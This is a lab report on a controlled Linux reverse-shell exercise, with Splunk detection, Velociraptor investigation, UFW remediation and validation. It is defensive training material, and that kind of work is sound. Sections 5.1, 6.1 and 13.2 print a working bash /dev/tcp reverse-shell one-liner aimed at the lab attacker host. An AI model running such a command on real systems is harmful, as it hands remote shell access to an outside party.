# Linux Reverse Shell

## Reverse-shell behavior

A reverse shell is a remote command-execution technique in which the target endpoint initiates an outbound connection to an attacker-controlled system. Once the connection is established, the attacker can interact with a shell running on the target through that communication channel.

Unlike a connection initiated directly by an attacker to a listening service on the target, a reverse shell originates from the target. This can allow the connection to use outbound network paths that may be permitted by the target's firewall policy.

Potential impacts include:

- Unauthorized remote command execution.
- Access to local files and system information.
- Execution of reconnaissance commands.
- Attempts to obtain higher privileges.
- Attempts at lateral movement or persistence.
- Communication with an external command-and-control endpoint.

# 1 MITRE ATT&CK mapping

| Technique | Technique ID | Observed relevance |
|:---|:---|:---|
| Command and Scripting Interpreter: Unix Shell | T1059.004 | Bash was used to execute commands through the interactive shell. |
| Non-Application Layer Protocol | T1095 | The reverse-shell communication used a direct TCP connection. |

These mappings describe the observed shell execution and network behavior.


# 2. Summary

A controlled Linux reverse-shell attack was conducted from a Kali Linux machine against an Ubuntu Linux endpoint. The target initiated an outbound TCP connection to the attacker-controlled listener on port `4444`, providing interactive shell access under the dedicated `soc_test` account (UID `1003`). The collected evidence confirmed command execution but did not establish successful privilege escalation to root.

The activity was investigated using Linux authentication logs, auditd telemetry, AppArmor events, endpoint process and network inspection, Splunk searches, and Velociraptor. The scheduled Splunk alert **Linux - Reverse Shell Detection** was confirmed to have triggered.

The endpoint was subsequently configured to deny outbound traffic to the known Kali attacker IP address using UFW. A later reverse-shell attempt to that destination was unsuccessful. The firewall DROP counter recorded matching traffic, while the tested SSH, Splunk Forwarder, and Velociraptor connections remained available.

Six evidence files were preserved with recorded SHA-256 hashes.

**Outcome:** The original reverse-shell attack succeeded and was investigated. The tested connection to the known attacker address was blocked during post-remediation validation.

# 3. Environment and Architecture

## 3.1 Laboratory infrastructure

| Component | Configuration |
|:---|:---|
| Attacker machine | Kali Linux |
| Attacker IP address | `192.168.64.6` |
| Target machine | Ubuntu Linux ARM64 |
| Target hostname | `amit-QEMU-Virtual-Machine` |
| Target IP address | `192.168.64.5` |
| Target account | `soc_test` |
| Target account UID | `1003` |
| Network interface | `enp0s1` |
| Reverse-shell destination | TCP `4444` |
| SIEM platform | Splunk Enterprise |
| Splunk server IP | `192.168.64.1` |
| Splunk receiving port | TCP `9997` |
| Splunk index | `main` |
| Endpoint investigation | Velociraptor |
| Velociraptor server IP | `192.168.64.1` |
| Velociraptor server port | TCP `8002` |

## 3.2 Telemetry sources

| Source | Investigation use |
|:---|:---|
| `/var/log/auth.log` | Authentication, sudo execution, and session activity |
| Linux auditd | Process execution, system calls, user activity, and security events |
| AppArmor audit events | Mandatory access-control denials |
| UFW / iptables counters | Firewall enforcement and blocked outbound traffic |
| Endpoint process inspection | Shell and process investigation |
| Endpoint network inspection | Active TCP connection investigation |
| Splunk | Centralized event analysis and detection |
| Velociraptor | Endpoint hunting and forensic investigation |

The relevant Splunk sourcetypes used in the searches included `auth-3` and `linux:audit`.



# 4. Attack Preparation

## 4.1 Attacker preparation — Kali Linux

The Kali machine was prepared to receive an incoming TCP connection on port `4444`. A listener was started at approximately **28 November 2026, 14:34:06 IST** and remained available for the controlled exercise.

The original report records that the listener was started, but does not preserve the exact listener startup command. No command has been added here because it cannot be verified from the recorded evidence.

## 4.2 Target preparation — Ubuntu Linux

The Ubuntu endpoint was the target of the simulation. The test used the dedicated `soc_test` account (UID `1003`) and the endpoint's configured shell environment. Network communication between the target (`192.168.64.5`) and Kali (`192.168.64.6`) was used for the test connection.

Authentication and audit telemetry were available for investigation, and the endpoint was monitored through Splunk Enterprise and Velociraptor.

# 5. Attack Execution

## 5.1 Reverse-shell command

The following command was executed on the Ubuntu target:

```bash
/usr/bin/timeout 60s bash -c 'bash -i >& /dev/tcp/192.168.64.6/4444 0>&1'
```

| Command element | Function |
|:---|:---|
| `/usr/bin/timeout` | Limits the execution duration. |
| `60s` | Sets the execution timeout. |
| `bash -c` | Executes the supplied shell command. |
| `bash -i` | Starts an interactive Bash shell. |
| `/dev/tcp/192.168.64.6/4444` | Uses Bash TCP redirection to connect to the Kali listener. |
| `0>&1` | Redirects standard input to the connection. |

The command was executed at approximately **28 November 2026, 14:35:06 IST**.

## 5.2 Execution result

The Kali listener received an incoming connection from the Ubuntu endpoint. An interactive shell was established under the following account:

```text
soc_test@amit-QEMU-Virtual-Machine:/home/victim$
```

The following identity commands were executed:

```bash
whoami
id
```

The resulting identity was:

```text
soc_test
```

The account was associated with UID `1003`.

**Execution result:** The reverse shell was successfully established and interactive command execution was obtained.

**Privilege escalation:** The collected evidence did not establish successful root-level privilege escalation.

# 6. Attack Effect Verification

The Ubuntu endpoint was inspected after execution to assess authentication activity, process state, network connections, audit events, and possible persistence.

## 6.1 Authentication and sudo activity

The authentication journal recorded the opening of a sudo session for `soc_test` at approximately `14:35:06 IST`. The associated command was recorded as:

```text
/usr/bin/timeout 60s bash -c bash -i >& /dev/tcp/192.168.64.6/4444 0>&1
```

The sudo session closed at approximately:

```text
28 November 2026 14:36:06 IST
```

This establishes that the recorded sudo session had closed by that time.

## 6.2 Process inspection

The endpoint was checked for remaining processes associated with the reverse-shell activity:

```bash
ps -ef | grep -E '[s]oc_test|[b]ash -i|[t]imeout 60'
```

The available evidence did not establish a persistent reverse-shell process after the original session ended.

## 6.3 Network connection inspection

The endpoint was checked for active TCP connections involving port `4444`:

```bash
sudo ss -tnp | grep ':4444' || echo "No active connection on port 4444"
```

Observed result:

```text
No active connection on port 4444
```

The check was performed at approximately `14:37:46 IST`.

## 6.4 AppArmor event

The audit records contained an AppArmor denial involving the `hostname` process.

| Field | Recorded value |
|:---|:---|
| Timestamp | `14:36:12.767 IST` |
| Process | `hostname` |
| Executable | `/usr/bin/hostname` |
| PID | `17379` |
| User | `soc_test` |
| AppArmor profile | `hostname` |
| Operation | `sendmsg` |
| Source address | `192.168.64.5` |
| Source port | `46170` |
| Destination address | `192.168.64.6` |
| Destination port | `4444` |
| Result | Denied |
| Error | `EACCES` |

AppArmor denied the recorded network-related operation for the `hostname` process. This was an additional security-control observation; it did not prevent the original reverse-shell establishment, which had already succeeded.

# 7. Splunk Monitoring and Detection

## 7.1 Ingested telemetry

The Ubuntu endpoint forwarded relevant telemetry to Splunk Enterprise.

| Field | Value |
|:---|:---|
| Index | `main` |
| Host | `amit-QEMU-Virtual-Machine` |
| Authentication sourcetype | `auth-3` |
| Audit sourcetype | `linux:audit` |
| Target IP | `192.168.64.5` |
| Attacker IP | `192.168.64.6` |
| Destination port | `4444` |

The searches used restricted time windows to correlate events with the attack exercise.

## 7.2 Original reverse-shell activity

The following SPL search was used to identify the original reverse-shell command in authentication telemetry:

```spl
index=main host="amit-QEMU-Virtual-Machine" sourcetype="auth-3"
earliest="11/28/2026:14:34:30" latest="11/28/2026:14:38:00"
"192.168.64.6" "4444"
| table _time host source sourcetype _raw
| sort _time
```

The search targeted the original attack window and the known attacker address and destination port.

## 7.3 Sudo and session activity

The following search was used to review authentication and sudo activity associated with the incident:

```spl
index=main host="amit-QEMU-Virtual-Machine" sourcetype="auth-3"
earliest="11/28/2026:14:34:30" latest="11/28/2026:14:38:00"
("sudo" OR "session opened" OR "session closed")
| table _time host source sourcetype _raw
| sort _time
```

This search supported correlation of the reverse-shell command with the account session lifecycle.

## 7.4 Network and AppArmor audit events

The following search was used to review relevant audit telemetry:

```spl
index=main host="amit-QEMU-Virtual-Machine" sourcetype="linux:audit"
earliest="11/28/2026:14:35:00" latest="11/28/2026:14:37:00"
"192.168.64.6" "4444"
| table _time host source sourcetype _raw
| sort _time
```

The investigation identified the AppArmor denial associated with the `hostname` process.

## 7.5 Post-remediation attempt

A second reverse-shell attempt was recorded after firewall remediation. The following search was used to locate the command attempt:

```spl
index=main host="amit-QEMU-Virtual-Machine" sourcetype="auth-3"
earliest="11/28/2026:15:13:40" latest="11/28/2026:15:14:10"
"192.168.64.6" "4444"
| table _time host source sourcetype _raw
| sort _time
```

The search returned the post-remediation command attempt at approximately:

```text
2026-11-28 15:13:53.411 IST
```

The authentication event establishes that the command was attempted. The firewall DROP counter and failed connectivity test provide the evidence that the connection was blocked.

## 7.6 Detection objective and alert

The detection objective was to identify suspicious reverse-shell activity by correlating shell execution, remote address and port indicators, and relevant authentication and audit events.

The investigation used the `auth-3` and `linux:audit` telemetry sources.
| Setting | Configured value |
|:---|:---|
| Alert name | `Linux - Reverse Shell Detection` |
| Alert type | Scheduled |
| Schedule | Every five minutes (`*/5 * * * *`) |
| Time range in alert editor | Last 15 minutes |
| SPL search window | Last 10 minutes (`earliest=-10m`) |
| Trigger condition | Number of results greater than 0 |
| Trigger setting | Once |
| Throttling | 10 minutes |
| Action | Add to Triggered Alerts |
| Permissions | Private |
| severity | High |
| Expiration | 24 hours |


The scheduled alert was confirmed to have triggered following the original attack exercise. The available investigation record does not independently establish successful email delivery.

## 7.7 Detection limitations

The searches used known indicators from this controlled simulation, including the attacker IP address and port `4444`. These indicators are useful for validating the exercise, but a production detection should not depend exclusively on a single IP address or port.

Further detection engineering could correlate:

- Suspicious shell execution and process ancestry.
- Unusual outbound TCP connections.
- Shell processes running under unexpected accounts.
- Authentication activity associated with unusual command execution.
- Connections to uncommon external destinations.

These are recommendations for future detection development; they are not claims that all these conditions were implemented in the current alert.

# 8. Velociraptor Endpoint Investigation

Velociraptor was used to investigate the Ubuntu endpoint and examine activity relevant to the reverse-shell incident. The Velociraptor client was confirmed to be running on the endpoint.

The investigation covered:

| Area | Investigation purpose |
|:---|:---|
| Process activity | Identify shell and related process execution. |
| Account activity | Examine the `soc_test` account and associated activity. |
| Network connections | Identify active or remaining connections involving port `4444`. |
| Authentication | Correlate account and session activity. |
| Persistence | Look for evidence of continuing unauthorized access. |
| Endpoint state | Assess the target after the original attack session. |

The endpoint findings were correlated with the authentication journal, audit records, process inspection, and network inspection. The investigation established that the original command ran under `soc_test`, the interactive shell was successfully established, the recorded sudo session closed, and no active connection on port `4444` or persistent reverse-shell process was established by the later checks.

The available    evidence does not preserve the complete executed VQL query text or a full exported hunt definition. Accordingly, this report records the investigation scope and findings without inventing VQL queries or claiming that illustrative queries were executed.

# 9. Digital Forensics and Impact Assessment

## 9.1 Evidence correlation

The investigation correlated the following evidence:

1. Kali listener activity.
2. Ubuntu reverse-shell execution command.
3. Authentication and sudo session records.
4. Linux audit events.
5. AppArmor denial records.
6. Endpoint process inspection.
7. Endpoint network connection inspection.
8. Splunk search results.
9. Post-remediation authentication and firewall evidence.

This correlation distinguished the original attack from the later post-remediation test.

## 9.2 Scope and impact

| Investigation question | Finding |
|---|---|
| Was the reverse shell established? | Yes. |
| Was interactive command execution obtained? | Yes. |
| Which account was used? | `soc_test`, UID `1003`. |
| Was root-level privilege escalation established? | No. |
| Was an active port `4444` connection found during the later endpoint check? | No. |
| Was a persistent reverse-shell process established by the inspected evidence? | No. |
| Was an AppArmor denial recorded? | Yes, involving `hostname` and `sendmsg`. |
| Was the known attacker destination blocked after remediation? | Yes. |
| Was legitimate management connectivity retained? | Yes, according to the recorded connectivity tests. |

The demonstrated impact was unauthorized interactive command execution under the dedicated `soc_test` account.

The examined evidence did not establish root-level access, a persistent reverse-shell process, a continuing connection after the original session, a confirmed persistence mechanism, or confirmed data exfiltration. These conclusions are limited to the artifacts and time windows examined during this investigation.

# 10. Evidence Preservation and Integrity

## 10.1 Evidence inventory

The investigation preserved the following evidence files:

| Evidence file | Size | SHA-256 |
|---|---:|---|
| `ub6.txt` | 19,094 bytes | `ae3730312b59cd330427e744688f6b12b8296f65f41ec88cccfc7079e9791a94` |
| `AuthenticationLog.csv` | 50,829 bytes | `2812501d54c6b7d9ad512928234c880bde010a7cd58fa4a06659ce6d4cc4fcef` |
| `psl6.csv` | 63,992 bytes | `95a927b18cb0e62990096fc26ca81e5bde43bf757359ad0732ceef7624a5d73a` |
| `Net.csv` | 1,778 bytes | `c10fa38bc8331397273f9c2a635578ccb9c62b72337c501df9760688ad3553ef` |
| `us.csv` | 3,251 bytes | `40f1aa5de8a64dac07c2fd74d324e97e366d2dc77e869f287e97f5833a884f32` |
| `splUb.csv` | 9,262 bytes | `99b329bb99cec85fd2c3008c70d5fb7194ba605951f1a648291e460c1e832323` |

## 10.2 Evidence description

| File | Evidence purpose |
|---|---|
| `ub6.txt` | Consolidated    execution, endpoint inspection, and investigation record. |
| `AuthenticationLog.csv` | Authentication and session telemetry. |
| `psl6.csv` | Process-related evidence. |
| `Net.csv` | Network-related evidence. |
| `us.csv` | User/account-related evidence. |
| `splUb.csv` | Splunk-collected Ubuntu telemetry. |

## 10.3 Integrity verification

SHA-256 hashes were recorded for all six evidence files. The recorded values should be compared with the files retained in the final evidence directory. If a file is modified, regenerated, or copied through a process that changes its contents, its hash must be recalculated and the evidence manifest updated.

# 11. Incident Response

## 11.1 Identification

The original reverse-shell activity was identified by correlating the executed command, authentication activity, audit events, and network-related evidence. The successful interactive shell established that the controlled attack had achieved its intended objective.

## 11.2 Containment

The original session was no longer active during the subsequent endpoint inspection. The known attacker destination was then restricted using UFW to prevent further outbound connections from the Ubuntu endpoint to the Kali attacker IP address.

## 11.3 Eradication

The original reverse-shell command was time-limited. The recorded sudo session closed, and subsequent process and socket checks did not establish a remaining reverse-shell process or active connection. The available evidence did not identify a persistence mechanism requiring removal.

The dedicated `soc_test` account was retained rather than unnecessarily deleting or disabling it.

## 11.4 Recovery

After the outbound restriction was applied, the required laboratory management connections were checked. The following services remained available:

- Splunk receiver on TCP `9997`.
- Velociraptor server on TCP `8002`.
- SSH access from the Kali machine to the Ubuntu endpoint.

The endpoint retained its required monitoring and administration functionality during the recorded checks.

# 12. Remediation and Security Hardening

## 12.1 Root cause

The original attack succeeded because the target endpoint could initiate an outbound TCP connection to the attacker-controlled listener, and the shell command used that connection for interactive command execution.

The remediation applied in this exercise was to deny outbound traffic to the known attacker IP address.

## 12.2 UFW configuration

| Firewall setting | Configuration |
|:---|:---|
| UFW status | Active |
| Default incoming policy | Deny |
| Default outgoing policy | Allow |
| Routed traffic | Disabled |
| SSH from Kali | Allowed |
| SSH from Mac | Allowed |
| Outbound traffic to Kali IP | Denied |

The outbound restriction was applied using:

```bash
sudo ufw deny out to 192.168.64.6
```

The rule restricted outbound traffic to the Kali attacker address.

## 12.3 Firewall enforcement evidence

The UFW output chain was inspected using:

```bash
sudo iptables -L ufw-user-output -n -v --line-numbers
```

The recorded firewall counter was:

```text
Chain ufw-user-output (1 references)

num  pkts  bytes  target  prot  opt  in  out  source       destination

1    8     480    DROP    all   --   *   *    0.0.0.0/0    192.168.64.6
```

The counter of eight packets and 480 bytes shows that traffic matching the outbound DROP rule was processed.

## 12.4 Further hardening recommendations

- Apply restrictive outbound network policies where operationally practical.
- Monitor unusual outbound TCP connections.
- Alert on suspicious shell execution and unexpected process ancestry.
- Monitor sudo and privileged command execution.
- Maintain auditd and AppArmor enforcement.
- Review unexpected user sessions and shell processes.
- Retain centralized authentication, audit, and endpoint telemetry.
- Periodically test firewall rules against authorized laboratory scenarios.

The applied rule is a targeted restriction for the known attacker IP. It does not prevent all possible reverse-shell connections to other destinations.

# 13. Post-Remediation Validation

Validation checked whether the known attacker destination was blocked while required management and monitoring services remained available.

## 13.1 Outbound connectivity test

The endpoint attempted to connect to the Kali system on TCP port `4444`. The connection did not succeed and timed out.

## 13.2 Reverse-shell test

The following command was used for the controlled post-remediation test:

```bash
sudo -u soc_test -- timeout 5s bash -c 'bash -i >& /dev/tcp/192.168.64.6/4444 0>&1'

echo "Exit code: $?"
```

Observed result:

```text
Exit code: 124
```

Exit code `124` indicates that the command reached its configured timeout. The exit code alone does not establish firewall enforcement; the firewall DROP counter provides the corresponding enforcement evidence.

## 13.3 Splunk verification

The post-remediation command attempt was found in Splunk at approximately:

```text
2026-11-28 15:13:53.411 IST
```

This confirmed that the test attempt was recorded in centralized telemetry.

## 13.4 Legitimate connectivity checks

| Connection | Recorded result |
|:---|:---|
| Ubuntu to Mac Velociraptor server, TCP `8002` | Successful |
| Ubuntu to Mac Splunk receiver, TCP `9997` | Established |
| Kali to Ubuntu SSH | Successful |
| Ubuntu to Kali TCP `4444` after remediation | Blocked / timed out |

## 13.5 Validation result

| Control or test | Result |
|:---|:---|
| Outbound restriction to known attacker IP | Applied |
| Firewall DROP counter | 8 packets / 480 bytes |
| Post-remediation reverse-shell attempt | Unsuccessful |
| Active connection on port `4444` during endpoint check | Not observed |
| Splunk telemetry forwarding | Retained |
| Velociraptor connectivity | Retained |
| SSH administration | Retained |

**Result:** The tested connection to the known Kali attacker IP was blocked, while the required management and monitoring connections remained functional.

# 14. Splunk Dashboard 

**Dashboard:** `Linux SOC - Attack Detection & Response`

| Dashboard panel | Purpose |
|:---|:---|
|    - Reverse Shell Execution | Displays the original reverse-shell execution evidence. |
|    - Post-Remediation Reverse-Shell Attempt | Displays the later attempt after the firewall restriction. |
|    - Sudo and Session Activity | Displays sudo execution and session lifecycle events. |
|    - Network Connection and AppArmor Denial | Displays relevant audit and network-related security events. |

The dashboard was recorded as complete at Stage 14. It provides a consolidated view of the original attack, authentication activity, post-remediation testing, and related network security events.

# 15. Learning 

1. Reverse shells use outbound connections; monitoring inbound traffic alone is insufficient.
2. Authentication and audit telemetry can provide evidence of shell execution and account activity.
3. Correlating SIEM events with endpoint process and network inspection strengthens investigation findings.
4. AppArmor can record operations denied by an application's security profile.
5. A targeted outbound firewall rule can contain communication to a known attacker destination.
6. Post-remediation testing must verify both security enforcement and legitimate service availability.
7. Forensic evidence should be preserved and integrity-checked as part of the investigation.
8. Detection logic should not rely exclusively on one attacker IP address or destination port.
